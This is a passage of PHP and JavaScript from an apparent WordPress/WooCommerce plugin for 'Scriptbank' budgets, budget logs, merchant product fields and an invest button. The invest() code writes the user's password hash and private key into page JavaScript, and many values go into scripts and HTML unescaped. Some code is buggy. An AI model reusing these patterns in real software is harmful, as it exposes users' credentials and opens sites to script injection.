					<label for="percentage-purchase"><strong><?php _e( 'Please Specify the Percentage','scriptbank' ); ?></strong></label>
					<div class="wp-pwd">
						<input type="number" name="percentage-purchase" id="percentage-purchase" class="input script-input" value="20" size="20" /><br>
						<i class="info"><strong><?php _e( 'This will be the Percentage Less in Product Sales Price. To Make Budget Execute, You May Need To Set Merchant Details On Each Product Edit Screens.','scriptbank' ); ?></strong></i>
					</div>
				</div>
				<?php
				submit_button();
				?>
				</form>
			</div>
			
			<script type="text/javascript">
			//getting the id's of elements in the form.
			
			let credit 		= document.getElementById('budgetCredit');
			
			if( Scriptbill.fiatCurrencies ){
				let crd, option, name;
				for( crd in Scriptbill.fiatCurrencies ){
					option = document.createElement('option');
					name 	= Scriptbill.fiatCurrencies[crd];
					option.setAttribute("value", crd );
					option.innerHTML 	= name;
					credit.appendChild( option );
				}
			}
			
			function checkProducts(){				
				let items = document.getElementById( "item-products" );
				//alert(items.value);
				let prodOpt = document.getElementById( "product-option" );
				let result  = document.getElementById( "result-div" );
				let prodSearch = items.value;
				
				result.style.display = "block";
				
				if( prodSearch.length < 3 ) {
					result.innerHTML = '<p>Please enter up to three characters to initiate the search</p>';
					return;
				}
				
				let durl  = new URL( window.location.href );
				durl.searchParams.set('prodSearch', prodSearch);
				durl.searchParams.set('ajax_nonce', local.nonce);
				fetch( durl ).then( response =>{
					let text = response.text();
					
					console.log( typeof text, JSON.stringify( text ) );
					
					if( text.includes("PRODUCT NOT FOUND") )
						return "NOT FOUND";
					
					return response.json();
				}).then( data =>{
					if( data == 'NOT FOUND' ) {
						result.innerHTML = "Product Not Found";
						return;
					}
					
					result.style.display = "none";
					let options = JSON.parse( data );
					let prodName;
					let option   = document.createElement('option');
					let opt;
					for( prodID in options ) {
						prodName = options[prodID];
						opt   = option.cloneNode();
						opt.innerText = prodName + ' ' + prodID;
						opt.value     = prodID;
						prodOpt.appendChild(opt);
					}
					
					prodOpt.style.display = "block";
				});
			}
						
			
			let autoGenerate 	= document.getElementById("generate-budget-item");
			let autoGenerateDiv	= document.getElementById("autogenerate-div");
			//list for displaying the items on this budget to the user.
			
			//this is useful for cloning input elements for hidden input.
			//to transport data from items to the server side
			let input 			= document.createElement('input');
			/* //register the click handler for the cancel item button
			function clearItem(){
				budgetItemForm.style.display = "none";
				budgetHome.style.display = "block";
				
				//emptying all the value of the elements in the item
				itemName.value = "";
				itemValue.value = "";
				itemProducts.value = "";
				itemAccType.value = "";
				scriptAddress.value = "";
				bankName.value = "";
				bankAccount.value = "";
				bankCountry.value = "";
				cryptoName.value = "";
				cryptoAddress.value = "";
				clientAddress.value = "";
				clientCountry.value = "";
				clientEmail.value = "";
				clientName.value = "";
				clientPhone.value = "";
				clientRegion.value = "";
			}
			cancelItem.addEventListener( "click", clearItem );
			submitItem.addEventListener( "click", function(){
				autoGenerateDiv.style.display = "none";
				delete sessionStorage.autoGenerate;
				let itemObj = {};
				itemObj.itemName 	= itemName.value;
				itemObj.itemID		= Date.now().toString();
				itemObj.itemValue 	= parseFloat( itemValue.value );
				itemObj.itemProduct = itemProducts.value;
				itemObj.accountType = itemAccType.value;
				itemObj.scriptbankAddress = scriptAddress.value;
				itemObj.bankName		= bankName.value;
				itemObj.bankAccount 	= bankAccount.value;
				itemObj.bankCountry		= bankCountry.value;
				itemObj.cryptoName		= cryptoName.value;
				itemObj.cryptoAddress	= cryptoAddress.value;
				itemObj.businessName	= clientName.value;
				itemObj.businessEmail	= clientEmail.value;
				itemObj.businessPhone	= clientPhone.value;
				itemObj.businessAddress	= clientAddress.value;
				itemObj.businessRegion	= clientRegion.value;
				itemObj.businessCountry	= clientCountry.value;
				
				let storedItems 		= localStorage.budgetItems;
				
				if( storedItems ){
					storedItems = JSON.parse( storedItems );
				}
				else {
					storedItems = {};
				}
				
				storedItems[itemObj.itemID] 	= itemObj;
				localStorage.budgetItems 		= JSON.stringify( storedItems );
				
				//clear the items from the form.
				clearItem();				
				
				let li = document.createElement('li');
				li.innerText = itemObj.itemName + ' $B ' + itemObj.itemValue;
				ul.setAttribute("class", "item-listing");
				li.setAttribute( "id", itemObj.itemID );
				li.setAttribute("onclick", "showItemObjects()");
				let span 	= document.createElement("span");
				span.innerText = "delete";
				span.setAttribute("onclick", "deleteItems()");
				span.setAttribute("itemid", itemObj.itemID );
				span.setAttribute("class", "spanny");
				ul.appendChild(span);
				ul.setAttribute( "id", "scriptbank-item-list" );
				let hiddenInput = input.cloneNode().setAttribute("type", "hidden");
				hiddenInput.setAttribute("value", JSON.stringify( itemObj ));
				hiddenInput.setAttribute("itemid", itemObj.itemID);
				
				//to create readable name for the input element we use a generic name.
				let inputName = parseInt( localStorage.getInputName );
				
				if( ! inputName ) {
					hiddenInput.setAttribute("name", "scriptbank_hidden_item_1");
					hiddenInput.setAttribute("id", "scriptbank_hidden_item_1");
					localStorage.getInputName = "1";
				} else {					
					hiddenInput.setAttribute("name", "scriptbank_hidden_item_" + inputName);
					hiddenInput.setAttribute("id", "scriptbank_hidden_item_" + inputName );
					inputName++;
					localStorage.getInputName = inputName;
				}
				ul.appendChild( li );
				//append list to item list				
				itemList.appendChild(hiddenInput);			
			});
			
			function deleteItems(){
				let itemID = this.getAttribute("itemid");
				let li		= this.parentElement;
				
				if( itemID && localStorage.budgetItems ){
					let items = JSON.parse( localStorage.budgetItems );
					
					if( typeof items[ itemID ] != "undefined" ){
						delete items[ itemID ];
					}
					
					localStorage.budgetItems = JSON.stringify( items );
				}
				let hiddenTag = document.querySelector("input[itemid='"+itemID+"']");
				
				if( hiddenTag ){
					hiddenTag.remove();
				}
				
				li.remove();
			}
			
			function showItemObjects(){
				let ID = this.getAttribute("id");
				let itemStorage = JSON.parse( localStorage.budgetItems );
				let item		= itemStorage[ID];
				
				if( ! item || typeof item != "object" ) return;
				
				//from now on, we start ppopulating the value of the form with the item 
				//element value.
				//populating the item name handler.
				itemName.value = item.itemName;
				itemValue.value = item.itemValue;
				itemProduct.value = item.itemProduct;
				
				//to add the acc type as value, we have to query the options with the value we 
				//have to set it as selected.
				let accTypeOpt = itemAccType.querySelector("option[value='"+item.accountType+"']");
				
				if( accTypeOpt && accTypeOpt != null ){
					accTypeOpt.setAttribute("selected", "selected");
				}
				
				//set the Scriptbank Address if set.
				scriptAddress.value = item.scriptbankAddress;
				
				//set the bank account details.
				bankName.value 		= item.bankName;
				bankAccount.value 	= item.bankAccount;
				
				//querying the bankcountry drop down.
				let bankCountryOpt = bankCountry.querySelector("option[value='"+item.bankCountry+"']");
				
				if( bankCountryOpt && bankCountryOpt != null ){
					bankCountryOpt.setAttribute("selected", "selected");
				}
				
				//setting the Cryptocurrency values.
				cryptoAddress.value = item.cryptoAddress;
				cryptoName.value	= item.cryptoName;
				
				//setting the client details.
				clientAddress.value = item.businessAddress;
				clientName.value	= item.businessName;
				clientPhone.value 	= item.businessPhone;
				clientEmail.value 	= item.businessEmail;
				clientRegion.value	= item.businessRegion;
				
				//querying the client country dropdown.
				let clientCountryOpt = clientCountry.querySelector("option[value='"+item.businessCountry+"']");
				
				if( clientCountryOpt && clientCountryOpt != null ){
					clientCountryOpt.setAttribute("selected", "selected");
				}
				
				//next is to hide the home tab to show the items tab.
				budgetHome.style.display = "none";
				budgetItemForm.style.display = "block";
			} */
			
			let products 		= JSON.parse( '<?php echo json_encode( get_posts( array('post_type' => 'product') ) ); ?>' );
			let ppPercent = document.getElementById("pp-percent-less");
			let ppProduct = document.getElementById("pp-product-equal");
			let ppSetProduct = document.getElementById("pp-set-product");
			let purchasePercent = document.getElementById("purchase-percent");
			
			autoGenerate.addEventListener("click", function(){
				autoGenerateDiv.style.display = "block";
				
				ppPercent.addEventListener("click", function(){
					purchasePercent.style.display = "block";
				});
				ppSetProduct.addEventListener("click", function(){
					purchasePercent.style.display = "none";
				});
				ppProduct.addEventListener("click", function(){
					purchasePercent.style.display = "block";
					let label = purchasePercent.querySelector("label");
					input     = purchasePercent.querySelector("input");
					let i = purchasePercent.querySelector("i");
					let strong = i.querySelector("strong");
					strong.innerText = '<?php _e( 'This will be the Percentage Increase in Product Sales Price. To Make Budget Execute, You May Need To Set Merchant Details On Each Product Edit Screens or Budget Item Page.','scriptbank' ); ?>';
					label.setAttribute("for", "percentage-purchase-high");
					input.setAttribute("name", "percentage-purchase-high");
					input.setAttribute("id", "percentage-purchase-high");
				});			
				
			});
			
			
			
			let percentLess = document.getElementById("sp-percent-less");
			let percentHigh = document.getElementById("sp-percent-high");
			let dividendLess = document.getElementById("sp-dividend-less");
			let dividendHigh = document.getElementById("sp-dividend-high");
			let percentEqual = document.getElementById("sp-percent-equal");
			let dividendEqual = document.getElementById("sp-dividend-equal");
			let sleepDiv	 = document.getElementById("sleeping-percent");
			
			percentLess.addEventListener("click", function(){
				sleepDiv.style.display = "block";
			});
			percentHigh.addEventListener("click", function(){
				sleepDiv.style.display = "block";
			});
			dividendLess.addEventListener("click", function(){
				sleepDiv.style.display = "block";
			});
			dividendHigh.addEventListener("click", function(){
				sleepDiv.style.display = "block";
			});
			percentEqual.addEventListener("click", function(){
				sleepDiv.style.display = "none";
			});
			dividendEqual.addEventListener("click", function(){
				sleepDiv.style.display = "none";
			});
			let wpPercentLess = document.getElementById("wp-percentage-less");
			let wpPercentHigh = document.getElementById("wp-percentage-high");
			let wpDividendLess = document.getElementById("wp-dividend-less");
			let wpDividendHigh = document.getElementById("wp-dividend-high");
			let wpPercentEqual = document.getElementById("wp-percentage-equal");
			let wpDividendEqual = document.getElementById("wp-dividend-equal");
			let partnerDiv	 = document.getElementById("working-percent");
			
			wpPercentLess.addEventListener("click", function(){
				partnerDiv.style.display = "block";
			});
			wpPercentHigh.addEventListener("click", function(){
				partnerDiv.style.display = "block";
			});
			wpDividendLess.addEventListener("click", function(){
				partnerDiv.style.display = "block";
			});
			wpDividendHigh.addEventListener("click", function(){
				partnerDiv.style.display = "block";
			});
			wpPercentEqual.addEventListener("click", function(){
				partnerDiv.style.display = "none";
			});
			wpDividendEqual.addEventListener("click", function(){
				partnerDiv.style.display = "none";
			});
			
			let budget_name 	= document.getElementById('budgetName');
			let budget_value 	= document.getElementById('budgetValue');
			let percentSleep 	= document.getElementById('percentage-sleep');
			let percentWork 	= document.getElementById('percentage-work');
			let budgetImages 	= document.getElementById('budgetImages');
			let budVideos 		= document.getElementById("budgetVideos");
			
			
			let dupVideos = document.getElementById("duplicateVideo");
			
			
			dupVideos.onclick = function(e){
				e.preventDefault();
				let newVideo = budVideos.cloneNode(true);
				
				if( ! localStorage.countVideos ){
					newVideo.setAttribute('id', budVideos.getAttribute('id') + '1' );
					localStorage.countVideos = '1';
				}
				else {
					let no = parseInt( localStorage.countVideos );
					no++;
					newVideo.setAttribute('id', budVideos.getAttribute('id') + no.toString() );
					localStorage.countVideos = no;
				}
				
				budVideos.parentElement.insertBefore( newVideo, budVideos );
			}			
						
			document.getElementById('submit').addEventListener('click', function(e){
				e.preventDefault();
				delete localStorage.countVideos;
				//alert("running budget!!!");
				let budget 			= JSON.parse( JSON.stringify( <?php echo json_encode( $budgetPrefs ); ?> ) );
				budget.name 		= budget_name.value;
				budget.value 		= budget_value.value;
				
				if( ! budget.budgetImages )
					budget.budgetImages = [];
				
				budget.budgetImages.push( budgetImages.value );
				
				if( ! budget.budgetVideos )
					budget.budgetVideos = [];
				
				budget.budgetVideos.push( budVideos.value );				
				
				if( percentLess.checked ){
					budget.sleepingPartner  = 'percent-less';
					budget.sleepingPartnerShare = percentSleep.value / 100;
				}
				else if( percentHigh.checked ) {
					budget.sleepingPartner  = 'percent-high';
					budget.sleepingPartnerShare = percentSleep.value / 100;
				}
				else if( dividendLess.checked ){
					budget.sleepingPartner  = 'dividend-less';
					budget.sleepingPartnerShare = percentSleep.value / 100;
				}
				else if( dividendHigh.checked ) {
					budget.sleepingPartner  = 'dividend-high';
					budget.sleepingPartnerShare = percentSleep.value / 100;
				}
				else if( dividendEqual.checked ) {
					budget.sleepingPartner  = 'dividend-equal';
				}
				else if( percentEqual.checked ) {
					budget.sleepingPartner  = 'percent-equal';				
				}
				
				
				if( wpPercentLess.checked ){
					budget.workingPartner  = 'percent-less';
					budget.workingPartnerShare = percentWork.value / 100;
				}
				else if( wpPercentHigh.checked ) {
					budget.workingPartner  = 'percent-high';
					budget.workingPartnerShare = percentWork.value / 100;
				}
				else if( wpDividendLess.checked ){
					budget.workingPartner  = 'dividend-less';
					budget.workingPartnerShare = percentWork.value / 100;
				}
				else if( wpDividendHigh.checked ) {
					budget.workingPartner  = 'dividend-high';
					budget.workingPartnerShare = percentWork.value / 100;
				}
				else if( wpDividendEqual.checked ) {
					budget.workingPartner  = 'dividend-equal';
				}
				else if( wpPercentEqual.checked ) {
					budget.workingPartner  = 'percent-equal';
				}
				
				budget.budgetType 		= "business";
				budget.orientation 		= "recursive";
				budget.stockID			= budget.name.replaceAll(' ', '').slice(0, 7).toUpperCase() + "STK";
				budget.budgetCredit     = credit.value;
				
				if( ppPercent.checked ){
					//alert("checked");
					let purchase = purchasePercent.querySelector("input");
					let x, product, iurl, hiddenIn, itemObj;
					for( x = 0; x < products.length; x++ ){
						product				= products[x];
						itemObj 			= Scriptbill.defaultItem;//START
						itemObj.itemName 	= product.post_title;
						itemObj.itemID		= Date.now().toString();
						itemObj.itemProduct = product.ID;
						itemObj.accountType = "scriptbank";
						iurl 				= new URL( window.location.href );
						iurl.searchParams.set('ajax_nonce' , local.nonce);
						iurl.searchParams.set('productID', product.ID);
						iurl.searchParams.set('search', 'value');
						fetch( iurl ).then( response =>{ return response.text(); }).then( result =>{
							result = Scriptbill.isJsonable( result ) ? JSON.parse( result ) : {};
							itemObj.itemValue  = result.value - ( result.value * ( purchase.value / 100 ) );
							itemObj.scriptbankAddress = scriptAddress.value;
							budget.budgetItems.push( itemObj );
						});					
					}
				}
				else if( ppProduct.checked ){
					let purchase = purchasePercent.querySelector("input");
					let x, product, iurl, hiddenIn, itemObj;
					for( x = 0; x < products.length; x++ ){
						product				= products[x];
						itemObj 			= Scriptbill.defaultItem;//START
						itemObj.itemName 	= product.post_title;
						itemObj.itemID		= Date.now().toString();
						itemObj.itemProduct = product.ID;
						itemObj.accountType = "scriptbank";
						iurl 				= new URL( window.location.href );
						iurl.searchParams.set('ajax_nonce' , local.nonce);
						iurl.searchParams.set('productID', product.ID);
						iurl.searchParams.set('search', 'value');
						fetch( iurl ).then( response =>{ return response.text(); }).then( result =>{
							result = Scriptbill.isJsonable( result ) ? JSON.parse( result ) : {};
							let salesValue 		=    result.value + ( result.value * ( purchase.value / 100 ) )
							itemObj.itemValue  	= result.value;
							itemObj.scriptbankAddress = scriptAddress.value;
							budget.budgetItems.push( itemObj );
							//this request should update the product value in the store.
							iurl.search = '';
							iurl.searchParams.set('ajax_nonce', local.nonce);
							iurl.searchParams.set('productID', product.ID);
							iurl.searchParams.set('productValue', salesValue);
							fetch(iurl);
						});					
					}
				}
				try{
					budget.budgetNote 		= JSON.parse( sessionStorage.currentNote ).noteAddress;
				} catch(e){
					alert("Error Setting Budget Note.This May Affect Budget Creation.");
				}
				
				Scriptbill.budgetConfig = JSON.parse( JSON.stringify( budget ) );
					//alert( Scriptbill.budgetConfig.name && Scriptbill.budgetConfig.value );
					
					console.log( "budget created: " + JSON.stringify( budget ) );
						
				if( Scriptbill.budgetConfig.name && Scriptbill.budgetConfig.value ){
					Scriptbill.createScriptbillBudget().then( block =>{
						if( block && ( block.transType == "CREATEBUDGET" || block.transType == "UPDATEBUDGET" ) && block.agreement ){
							console.log( "Budget Block: " + JSON.stringify( block ) );
							alert("budget Created!!!");
							let turl 	= new URL(window.location.href);
							budget 		= JSON.parse( JSON.stringify( block.agreement ) );
							turl.search = '';
							turl.searchParams.set('site_budget', JSON.stringify( budget ));
							turl.searchParams.set('ajax_nonce', local.nonce);
							fetch( turl ).then( response =>{
								return response.json();
							}).then( data =>{
								alert("returned Budget Data: " + JSON.stringify( data ) );
								if( data && data.budgetSet == "TRUE" ){
									alert("Budget Successfully Set On Server");
									setTimeout(()=>{
										location.reload();
									}, 3000);
								} else if( data && data.error ){
									alert( "Error Setting Budget On Server" );
								} else {
									alert( "Error Setting Budget On Server: empty data string" );
								}
							});
						} else {
							alert( "error Occured While Creating Budget. Please Try Again or Contact Scriptbank if the Error Persist " );
						}
					}).catch( error =>{
						alert("Couldn't Process Your Create Budget Transaction Because of an Error. Please Contact Scriptbank Before Re Running Your Budget Transaction.");
					});					
				}
			});
			
			
			</script>
			<style>
			.w3-card,.w3-card-2{
				box-shadow:0 2px 5px 0 rgba(0,0,0,0.16),0 2px 10px 0 rgba(0,0,0,0.12);
				padding: 5px;
				margin: 2px 5px 2px 5px;
				}
			.w3-container,.script-panel{padding:0.01em 16px}.script-panel{margin-top:16px;margin-bottom:16px}
			</style>
			<?php					
		}
		
		public function output_budget_log(){
			
			$regs 		= get_site_option( "businessRegisteration" );
			
			if( is_null( $regs ) || ! $regs ){
				echo '<div class="script-modal" id="modal" style="display:block"><div class="script-modal-content script-padding-24 script-border-red" style="padding:50px;"><p class="script-text script-center script-large script-margin-left script-text-red">You haven\'t Registered With Scriptbill. You Need this Registeration To Start Using and Mining Your Scriptbank Credit on This Website Through Sales and Investment. You can Register Now on This Website By Visiting The <a href="'.admin_url().'admin.php?page=cmbf-registration.php">CMBF Registeration Page.</a></p></div></div>';
				return;
			}
			
			?>
			<p>
				<h4 class="script-text script-large">Scriptbank Budget Log</h4>
				<i class="script-text script-small">Logs of all activities connected to your budget</i>
				<div class="script-container script-padding" id="budget-log-div"></div>
			</p>			
			<?php $site_budget = get_site_option("scriptbank_site_budget");?>
			<script type="text/javascript">
			Scriptbill.budgetID 	= '<?php echo $site_budget['budgetID']; ?>';
			let budgetBlocks = Scriptbill.getTransBlocks();
			let table, tr, td;
			let logDiv 	= document.getElementById("budget-log-div");
			table 	= document.createElement('table');
			tr		= document.createElement('tr');
			table.setAttribute("class", "script-table-all");
			td = document.createElement("td");
			td.setAttribute("class", "script-padding");
			let td1 = td.cloneNode();
			td1.innerHTML  = '<p class="script-text" style="font-weight:bold;">Budget Name</p>';
			let td2 = td.cloneNode();
			td2.innerHTML  = '<p class="script-text" style="font-weight:bold;">Budget Value</p>';
			let td3 = td.cloneNode();
			td3.innerHTML  = '<p class="script-text" style="font-weight:bold;">Transaction Type</p>';
			let td4 = td.cloneNode();
			td4.innerHTML  = '<p class="script-text" style="font-weight:bold;">Transaction Value</p>';
			let td5 = td.cloneNode();
			td5.innerHTML  = '<p class="script-text" style="font-weight:bold;">Total Items</p>';
			tr.appendChild(td1);
			tr.appendChild(td2);
			tr.appendChild(td3);
			tr.appendChild(td4);
			tr.appendChild(td5);
			table.appendChild(tr);
			
			if( budgetBlocks && budgetBlocks.length > 0 ){
				let x, block, tr2, agreement;
				for( x = 0; x < budgetBlocks.length; x++ ){
					block 			= budgetBlocks[x];
					agreement 		= block.agreement;
					tr2 			= tr.cloneNode();
					td1  			= td.cloneNode();
					td1.innerHTML 	= '<p class="script-text">'+agreement.budgetName+'</p>';
					td2  			= td.cloneNode();
					td2.innerHTML 	= '<p class="script-text">'+agreement.value+'</p>';
					td3  			= td.cloneNode();
					td3.innerHTML 	= '<p class="script-text">'+block.transType+'</p>';
					td4  			= td.cloneNode();
					td4.innerHTML 	= '<p class="script-text">'+block.transValue+'</p>';
					td5  			= td.cloneNode();
					td5.innerHTML 	= '<p class="script-text">'+(agreement.budgetItems.length ? greement.budgetItems.length : 0)+'</p>';
					tr2.appendChild(td1);
					tr2.appendChild(td2);
					tr2.appendChild(td3);
					tr2.appendChild(td4);
					tr2.appendChild(td5);
					table.appendChild(tr2);
				}
				
				logDiv.appendChild( table );
			}
			else {
				logDiv.innerHTML = '<p class="script-text script-medium"> Sorry, no Budget Log to Present Yet!!!</p>';
			}
			</script>
			<?php
			
		}
		
		public function add_woocommerce_fields(){
			global $woocommerce, $post;
			$budgetPrefs = get_site_option('scriptbank_site_budget');
			$dir 		= plugin_dir_path(__FILE__);
			$scripts 	= file_get_contents( $dir . 'js/prod-budget.js' );
			echo '<div class=" product_custom_field ">';
				
				
				
			//custom radio
			woocommerce_wp_radio(
				array(
					'id'	=> '_manufacturer_or_restocker',
					'label'	=> '',
					'value'	=> 'Restocker',
					'options'	=> array(
						'manufacturer'	=> 'Manufacturer',
						'restocker'		=> 'Restocker'
					),
					'description'	=> 'Are you the Manufacturer of this Product or a Restocker. If Manufacturer, Your Purchase Value will be the Total Value of Items on this Product. Restocker! Then Simply Enter Your Purchase Value and Set Your Merchant\'s Address . This will help us structure your budget and help investors calculate their expected profits.',
					'desc_tip'		=> true
				)
			);				
								
			woocommerce_wp_text_input(
				array(
					'id'          => '_item_product_value',
					'label'       => __( 'Purchase Value', 'scriptbank' ),
					'type'		 => 'number',
					'placeholder' => 'Purchase Value Of This Product',
					'desc_tip'    => true,
					'description' => 'required by investors to calculate profit made per transaction on this product.',
					
				)
			);
				
			woocommerce_wp_text_input(
				array(
					'id'          => '_merchants_note_address',
					'label'       => __( 'The Note Address of Merchant', 'scriptbank' ),
					'placeholder' => 'Merchant\'s Note',
					'desc_tip'    => true,
					'description' => 'This should be a Scriptbank Note Address or Product ID of the Merchant Who Sells This Product. If the Merchant Do Not Have A Note Address, Leave Empty to Automatically Generate One For The Merchant Right Away. From this Note, The Merchant Would be Receive Funds in Any Currency Through The Decentralized Exchange System in Scriptbank Credit.',
					'style'		  => 'display:none;'
						
				)
			);
			woocommerce_wp_text_input(
				array(
					'id'          => '_merchants_email_address',
					'label'       => __( 'The Email Address of Merchant', 'scriptbank' ),
					'type'			=> 'email',
					'placeholder' => 'Merchant\'s Email',
					'desc_tip'    => true,
					'description' => 'Scriptbank may need this to communicate alerts to this transaction with the Merchant.',
					'style'		  => 'display:none;'
						
				)
			);
			woocommerce_wp_text_input(
				array(
					'id'          => '_merchants_phone_number',
					'label'       => __( 'The Phone Number of The Merchant', 'scriptbank' ),
					'type'			=> 'tel',
					'placeholder' => '',
					'desc_tip'    => true,
					'description' => 'Scriptbank may need this to communicate alerts to this transaction with the Merchant.',
					'style'		  => 'display:none;'
						
				)
			);woocommerce_wp_text_input(
				array(
					'id'          => '_merchants_business_region',
					'label'       => __( 'The Business Region of the Merchant', 'scriptbank' ),
					'type'			=> 'text',
					'placeholder' => 'Merchant\'s Region',
					'desc_tip'    => true,
					'description' => 'Scriptbank may need this to assign an appropraite Business Manager for this transaction.',
					'style'		  => 'display:none;'
						
				)
			);woocommerce_wp_text_input(
				array(
					'id'          => '_merchants_business_country',
					'label'       => __( 'The Country the Merchant Operates from', 'scriptbank' ),
					'type'			=> 'text',
					'placeholder' => 'Merchant\'s Country',
					'desc_tip'    => true,
					'description' => 'Scriptbank may need this to assign an appropraite Business Manager for this transaction.',
					'style'		  => 'display:none;'
						
				)
			);
					
			woocommerce_wp_text_input(
			  array(
				'id'          => 'save_item_button',
				'label'       => '',
				'class'			=> 'button',
				'type'			=> 'button',
				'desc_tip'    	=> false,
				'value' 		=> 'Save Item',
				'style'			=> 'display:none;'		
				)
			);
			echo '</div>';
			if( $scripts ){
				echo '<script type="text/javascript">' . $scripts . '</script>';
			}
		}
		
		/*Woocommerce Functions*/
		public function invest(){
			/* global $product;
			$productID 		= $product->ID; 
			pX9ydmjBiOlQD7QlkAMg9iMB3FX_D2Le3lrDPOBRSqz7WqriyGOz9vW6LUls3xvdP21fyNfT0m-10JUzjN5XndnESR2g6UGIMAidqJMtgmEZO19lL0c95dC8u3wDlYvBC0kz5l1yUfIKkBhbMkWVTa4BkTaHSZknwt2H4OddoNU*/
			$user 			= wp_get_current_user();
			$scriptKey 		= get_user_meta( $user->ID, 'current_scriptbank_key', true );
			$scriptNote 	= get_user_meta( $user->ID, 'current_scriptbank_note', true );
			$budgetPrefs	= get_site_option("scriptbank_site_budget");
			
			if( ! $scriptKey && ! $scriptNote ) return;
			?>
			<div class="investBtn">
				<button class="primary Btn" id="scriptInvest">Invest on Store</button>
				<span class="" id="details" style="display:none;"></span>
			</div>
			<script type="text/javascript">
				let invest = document.getElementById('scriptInvest');
				let info  = document.getElementById("details");
				invest.addEventListener('click', function(){
					let amount = prompt("Amount to Invest", 100);
					let productID = '<?php echo $budgetPrefs['budgetID']; ?>';
					let password  = '<?php echo $user->user_pass; ?>';
					password 	  = CryptoJS.MD5( password ).toString( CryptoJS.enc.Base64 );
					let walletID, noteAddress, note;
					
					if( sessionStorage.currentNote ){
						note 			= JSON.parse( sessionStorage.currentNote );
						walletID 		= note.walletID;
						noteAddress 	= note.noteAddress;
					}
					else if( Scriptbank ){
						Scriptbill.setPrivateKey( '<?php echo $scriptKey; ?>' );
						try{
							note 		= JSON.parse( Scriptbill.decrypt( '<?php echo $scriptNote; ?>' ) );
							walletID	= note.walletID;
							noteAddress = note.noteAddress;
						} catch(e){
							alert(e);
						}
					}
					
					if( amount != null ){
						
						if( Scriptbank && note ){
							Scriptbill.note 	= note;
							Scriptbill.password = password;
							Scriptbill.invest( productID, amount );							
							info.innerText 		= "Investment Complete. Your Scriptbank Stock Note Will Soon Arrive.";
							info.style.display 	= "block";
						}
						else {
							info.innerText = "Investment Aborted, Please Try Again With A Valid Scriptbank Note";
							info.style.display 	= "block";
						}
					}
				});
			</script>
			<?php
		}
		
		/* public function save_block(){
						
			if( ! isset( $this->current_block ) && ! isset( $this->current_block['blockID'] ) ) return 'No Way';		
							
			$table 				= 'scriptTransactions';
			$agreeTable 		= 'scriptAgreements';
			
			$block 				= $this->current_block;
					
			if( $block['exchangeNote'] ){
				$exchangeNote 		= $block['exchangeNote'];
				$block['exchangeNote']  = $exchangeNote['exchangeID'];
				$exTable 			= 'scriptExchanges';
				$this->save_table( $exTable, $exchangeNote, 'exchangeID' );
			}			
					
			if( $block['agreement'] ){
						
				if( ! empty( $block['productID'] ) && is_array( $block['agreement'] ) ){
					$productTable 	='productStore';
					$productInfo = $block['agreement'];
					if( ! array_key_exists( 'name', $productInfo ) || ! array_key_exists( 'value', $productInfo ) || ! array_key_exists( 'description', $productInfo ) ){
						if( array_key_exists('agreeID', $productInfo) ){
							$this->save_table( $agreeTable, $productInfo, 'agreeID' );
							$block['agreement'] = $productInfo['agreeID'];
						}
					}
					else {
						$this->save_table( $productTable, $productInfo, 'productID' );
						$block['agreement'] = $productInfo['productID'];
					}
				}
				else if( ! empty( $block['budgetID'] ) && is_array( $block['agreement'] ) ){
					$budgetTable 	= 'scriptBudgets';
					$productInfo = $block['agreement'];
					if( ! array_key_exists( 'recursion', $productInfo ) || ! array_key_exists( 'budgetDesc', $productInfo ) || ! array_key_exists( 'budgetID', $productInfo ) ){
						if( array_key_exists('agreeID', $productInfo) ){
							$this->save_table( $agreeTable, $productInfo, 'agreeID' );
							$block['agreement'] = $productInfo['agreeID'];
						}
					}
					else {
						$this->save_table( $budgetTable, $productInfo, 'budgetID' );
						$block['agreement'] = $productInfo['budgetID'];
					}
					
				}
				else if( is_array( $block['agreement'] ) && array_key_exists('agreeID', $block['agreement'] ) ){
					$this->save_table( $agreeTable, $productInfo, 'agreeID' );
					$block['agreement'] = $productInfo['agreeID'];
				}
			}
					
			if( $block['agreements'] && count( $block['agreements'] ) > 0 ){
				foreach( $block['agreements'] as $key => $agreement ){
					$this->save_table( $agreeTable, $agreement, 'agreeID' );
					$block['agreements'][ $key ] = $agreement['agreeID'];
				}
			}
					
			$this->save_table( $table, $block, 'blockID' );
					
			if( ! get_site_option( $block['blockID'] ) ) {
				update_site_option( $block['blockID'], serialize( $block ) );		
			}

			$this->verify_block();
			$this->share_block();
		} */

		private function add_bsa_advert(array $args){
			$adsBlock =$args;
			$args 		= array();

			$defaults = array(
				'id'	=> null,
				'sapce_id'	=> rand(1,3),
				'ad_name'	=> '',
				'buyer_email'	=> 'email@gmail.com',
				'title'		=> '',
				'description'	=> '',
				'button'	=> 'Buy Now',
				'url'		=> $_SERVER['REQUEST_URI'],
				'img'		=> '',
				'html'		=> '',
				'optional_field'	=> '',
				'ad_model'		=> '',
				'ad_limit'	=> 0,
				'capping'	=> '',
				'cost'		=> 50,
				'paid'		=> 0,
				'starts'	=> null,
				'ends'		=> null,
				'show_in_country'	=> null,
				'show_in_advanced'	=> null,
				'status'		=> null
			);
			$args = wp_parse_args($defaults, $args);
			$model 		= new BSA_PRO_Model();
			//($id, $space_id, $ad_name, $buyer_email, $title, $description, $button, $url, $img, $html, $optional_field, $ad_model, $ad_limit, $capping, $cost, $paid, $starts = null, $ends = null, $show_in_country = null, $show_in_advanced = null, $status = null)
			return $model->addNewAd(compact($args));
			
		}
		
		
		public function save_block( $streamKey = ""){
			
			global $wpdb;
			
			if( ! isset( $this->current_block ) && ! isset( $this->current_block['blockID'] ) ) return 'No Way';
			$user_dir 		= array();
			
			if( $streamKey )
				$user_dir 		= (array) get_site_option( $streamKey );
			
			$dir 			= (array) get_site_option( "scriptbank_block_data" );
							
			if( ! $dir['map']){
				$dir['map'] = array();
			}
			if( ! $user_dir['map'] ){
				$user_dir['map'] = array();
			}
						
			$map 			= $dir['map'];
			$user_map 		= $user_dir['map'];
			$block 			= $this->current_block;
							
			if( $block && $block['blockID'] ){
				delete_site_transient($streamKey);
				$filename 	= $dir [ $block['blockID'] ];
				if( gettype( $map ) == "string" )
					$map  		= (array) @json_decode( $map, true );
				
				else 
					$map 		= (array) $map;
				
				if( gettype( $user_map ) == "string" )
					$user_map  		= (array) @json_decode( $user_map, true );
				
				else 
					$user_map 		= (array) $user_map;
				
				$keys 			= array_keys( $block );
								
				foreach( $keys as $key ){
				
					if( gettype($block[$key]) != "array" ){
						if( ! $map[$key] )
							$map[$key] = array();
						
						if( ! $user_map[$key] )
							$user_map[$key] = array();
										
						array_push( $map[$key], $block[$key] );
